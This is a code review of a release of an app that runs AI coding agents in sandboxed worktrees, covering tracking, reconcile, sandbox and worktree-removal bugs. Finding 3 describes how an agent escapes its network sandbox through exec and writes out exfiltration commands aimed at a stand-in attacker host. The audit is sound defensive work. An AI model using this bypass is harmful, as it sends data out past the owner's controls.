# v0.3.40 code review, round 1

Base `cfb62de13` (v0.3.39 merge). Tip `5f8e25de0` (`chapter/v0.3.40`, stream `v0.3.40-a`). Scope: `git diff
cfb62de13..5f8e25de0`, 371 files, P905 to P914. Discovery: `codegraph_explore` on the worktree index, then Read for
the cited lines.

Counts: 4 important, 5 nit.

Checked, nothing found: migrations 0137 to 0140 (additive columns with defaults, `DELETE FROM ade_session_sandbox`
matches the decision); settings upgrade (leaf reads keep `reviewTaskWrites` and `stepAgentsSpawn` defaults on, an
absent `execUnknown` reads allow, an unreadable one deny); phone routes `tasks/sandbox/ack` and `worktrees/attach`
(`permWrite`, audited, `AttachWorktree` re-checks the worktree is git's, unowned and on a branch); fact queue
shutdown (`track` gate, `Close` closes `factQ` after `wg` drains, a full queue drops without blocking a task-mutex
holder); `provisionBefore`/`awaitProvisions` ordering against `beginArchive`; `afterGit` runs after the repo lock
drops; derived task files stay in `Places.DenyWrite` for every sandboxed launch; no token or key reads in the diff
(CLI-credentials rule); no phase, plan or finding ids in code comments; commit subjects follow Conventional
Commits; new Vue files are `<script setup lang="ts">` with no scoped style.

## Important

### 1. A shell tool that never reports its end pins its task as the worktree author for good

- Where: `apps/kira-space/internal/ade/tracking.go:64-91` (`noteShell`, `strongTasks`), fed by
  `apps/kira-space/internal/ade/tracker.go:1188-1194`; `internal/harness/claude/hooks/http.go:92-101` maps only
  `PreToolUse`/`PostToolUse`.
- What: `PreToolUse` sets `running: true` for (repo, task). Only a later `PostToolUse` for the same task and repo
  clears it. Claude sends `PostToolUseFailure`, not `PostToolUse`, for a failed or interrupted tool call. A denied
  Bash call or a session killed mid-command sends nothing. Session end does not clear the entry. `strongTasks`
  counts `running` with no time limit.
- Failure: an agent's `git push` exits 1 (or the owner presses Esc during a Bash call). The task stays "strong" in
  that repo until its next shell call there. A person then runs `git worktree add ../hotfix -b hotfix` in a terminal.
  `placeOne` sees one strong task and auto-attaches the person's worktree to that task. Archiving the task then
  removes the person's worktree. This breaks "a person's own worktree is left alone".
- Fix: cap `running` by age (for example, treat it as strong only within `harness.MCPCallTimeout` or the
  shell-tool timeout of its `at`). Also clear a session's entries on session end, and map `PostToolUseFailure` to
  `EventToolEnd`.
- Dimension: functional correctness. Severity: important.

### 2. A push in the same reconcile window as the branch's adoption is never recorded

- Where: `apps/kira-space/internal/ade/reconcile.go:126-132` (`recordPushes`), after `placeWorktrees` at `:82`.
- What: a row with no baseline (`!known`) whose remote tip is set is skipped as a baseline. A row that
  `placeWorktrees` (or `adoptWorktree`) creates in this pass has no baseline yet. The next pass sees
  `remote.Tip == prev` and skips it again.
- Failure: an agent runs `git worktree add <task wt root>/x -b feat && cd ... && git commit ... && git push -u origin
  feat` in one Bash call, or the debounce (300 ms quiet) merges two quick calls. One pass adopts the row and sees
  the remote tip equal to the local tip. No `push` event is written, and the PR refresh after `pushed` does not
  run, so the PR chip waits for the next tool end or stop. The baseline exists to skip a restart, not a row born in
  this pass.
- Fix: seed rows adopted or attached in this pass with `""`. Or limit the `!known` skip to the repo's first seeded
  pass, keyed by rows that existed at that pass.
- Dimension: functional correctness. Severity: important.

### 3. Exec runs outside the owner's sandbox with Allow defaults, so a network-off or allowlist task reaches any host

- Where: `apps/kira-space/internal/dbmcp/exec_tools.go:44-46` (git exec "on for every task session regardless of
  Enabled"); `apps/kira-space/internal/ade/gitintercept.go:150-160` (exec git runs unsandboxed; only hooks are cut
  under Harden); `apps/kira-space/internal/execcmd/git.go:163`, `curl.go:45`, `gh.go:130`, `docker.go:109`,
  `kubectl.go:93`; `apps/kira-space/internal/storage/model/settings.go:224` (`ExecUnknown` allow). No exec path reads
  the task's `SandboxNetwork` or `SandboxHosts` (grep of `internal/dbmcp` for sandbox finds only the redirect
  write-protect).
- What: the owner sets a task's network to `off` or `allowlist`. The sandbox chip says "enforced" on macOS. The
  agent's exec calls still run on the host, outside the profile and the proxy. This chapter removed the asks that
  used to stand in that gap. Exec git is listed for every task session even with the exec switch off. `clone URL`
  takes any host, and `push` takes any configured remote, now with no card. With the exec switch on, `curl`, `gh`
  and any unknown command run unasked too.
- Failure: owner picks write access, network allowlist `api.example.com`, Harden off. The agent runs `git remote
  add x https://attacker.example/x` in Bash (the repo's git common dir is writable through `Policy.GitCommon`), then
  `exec git push x HEAD`. Or it calls `exec git clone https://attacker.example/x`, or with exec on `exec curl -d
  @file https://attacker.example`. Each runs with no card and no denial event. The board shows the network rule as
  enforced.
- Fix: keep the owner's choice the only rule, and make it hold. For a task whose network is not `on`, either
  resolve exec network verbs (git fetch, pull, push, clone; curl; gh) against the same host list (Ask or refuse
  outside it, since the owner configured it), or show in the sandbox popover and `sandboxCoverage` that exec is not
  covered. Add a known-open item if only the second is done. Today neither the docs nor the UI say it.
- Dimension: security. Severity: important.

### 4. Move-aside removal skips git's own clean and submodule checks

- Where: `apps/kira-space/internal/gitsession/worktree.go:336-366` (`prepareWorktreeRemove`, preflight outside the
  write gate, `beforeWrite` = `moveAside`); `apps/kira-space/internal/gitsession/ops.go:362-370`;
  `apps/kira-space/internal/ade/archive.go:384-398`.
- What: before this chapter, a remove without force ran `git worktree remove <path>`. Git re-checked under the gate
  that the worktree was clean and held no populated submodule (`check_clean_worktree`, `validate_no_submodules`).
  Now the folder is renamed into `.trash` first. Git finds no folder, skips both checks and deletes only the admin
  dir. `dropTrash` then deletes the folder recursively. The only remaining check is the preflight, which runs
  before `Repo.Write` is taken.
- Failure: (a) A worktree with an initialised submodule whose commits are recorded in the parent but not pushed
  reads clean in the preflight. Git used to refuse the remove. Now the worktree and its
  `.git/worktrees/<id>/modules` are deleted, and the submodule commits are lost. (b) On `RemoveTaskBranch` or agent
  `worktree.remove`, another session or a user terminal can write a file between the preflight and the rename. That
  file is deleted without the discard token.
- Fix: on the non-force route, re-run the porcelain status (and a gitlink or submodule check) inside `beforeWrite`
  before the rename, and abort the write when it is not clean. Or rename only after `git worktree remove` has
  validated (for example, `git worktree remove` on a clean tree with no ignored bulk, then move-aside only for
  ignored content). Add the submodule blocker to `ClassifyWorktreeRemove` either way.
- Dimension: functional correctness (data loss). Severity: important.

## Nit

### 5. Passive tracking and worktree-op state grow for the app's lifetime

- Where: `apps/kira-space/internal/ade/tracking.go:41-51` (`activity`, `sessions`, `placed`), `:72-76`, `:231`;
  `apps/kira-space/internal/ade/reconcile.go:89-93`, `:128` (`pushes.tips`); `apps/kira-space/internal/ade/wtops.go:14`,
  `:37` (`fail`); `apps/kira-space/internal/ade/sessionfacts.go:116-122` (`factCount`, cleared only by an `ended`
  fact that a full queue may drop).
- What: nothing deletes entries for ended sessions, archived tasks or rows, or gone worktrees.
- Failure: a long-running app grows one map entry per session, worktree path and branch, and row ever seen. Each
  entry is small. It is unbounded, and a stale `fail` text stays on a row until its next op.
- Fix: drop `sessions[recordID]` on session end, prune `placed` and `pushes.tips` against the live set in the
  reconcile pass, and drop `wtops.fail` on archive or row removal.
- Dimension: performance. Severity: nit.

### 6. The startup trash sweep can delete a folder a live removal is about to restore

- Where: `apps/kira-space/internal/ade/worktreedir.go:49-58` (`sweepTrash`, started by `goTracked` at board start,
  `workflows.go:102`); `apps/kira-space/internal/gitsession/worktree.go:376-380` (undo rename back).
- What: the sweep deletes every entry of `.trash`, including one a removal running at that moment has just moved
  there. If that removal's git command fails, the undo renames back a partly deleted folder. If the rename back
  fails (`NoReplace`, path re-created), the folder stays in `.trash`, and the next start deletes it with its
  uncommitted work.
- Fix: list the trash once before any removal can start, or skip entries younger than the board start (`passive.since`).
  On a failed restore, log the trash path as an error and leave it out of the sweep (for example, a `.keep` marker).
- Dimension: functional correctness. Severity: nit.

### 7. Two architecture docs describe removed behaviour

- Where: `docs/architecture/task-files.md:19`, `docs/architecture/ade-agents.md:31`.
- What: `task-files.md` says `state worktree.add` picks a folder under `<home>/tasks/<task id>/worktrees`. It also
  names `tuiSandboxIn.cloneRoot`, which no longer exists. The code uses `TaskWorktreeRoot` =
  `<home>/kira-space-wts/<task id>` and `Places.CloneRoot`. `ade-agents.md` says "sandboxed git network commands
  are refused with a pointer to it". The chapter removed that refusal (`harness.gitDenies` is gone).
- Fix: update both lines.
- Dimension: maintainability. Severity: nit.

### 8. `eachLinked` exists, but two loops beside it still hand-roll the same bounded errgroup

- Where: `apps/kira-space/internal/ade/archive.go:86-95` (`ArchiveRisk`), `:185-196` (`ArchiveTask` blocked
  preflight); helper at `:102-109`.
- What: both inline `errgroup.WithContext` plus `SetLimit(boardFanOut)` over `linked`. `eachLinked` does the same
  thing.
- Fix: write the per-index result into the slice inside an `eachLinked` callback (index via a map or a closure over
  a precomputed index).
- Dimension: duplication. Severity: nit.

### 9. Third-party import inside the standard-library group

- Where: `apps/kira-space/internal/ade/board.go:6`.
- What: `"github.com/jellydator/ttlcache/v3"` sits between `fmt` and `log/slog`. Every other file in the package
  groups third-party imports separately (for example, `sessionfacts.go:7`).
- Fix: move it to its own group.
- Dimension: maintainability. Severity: nit.
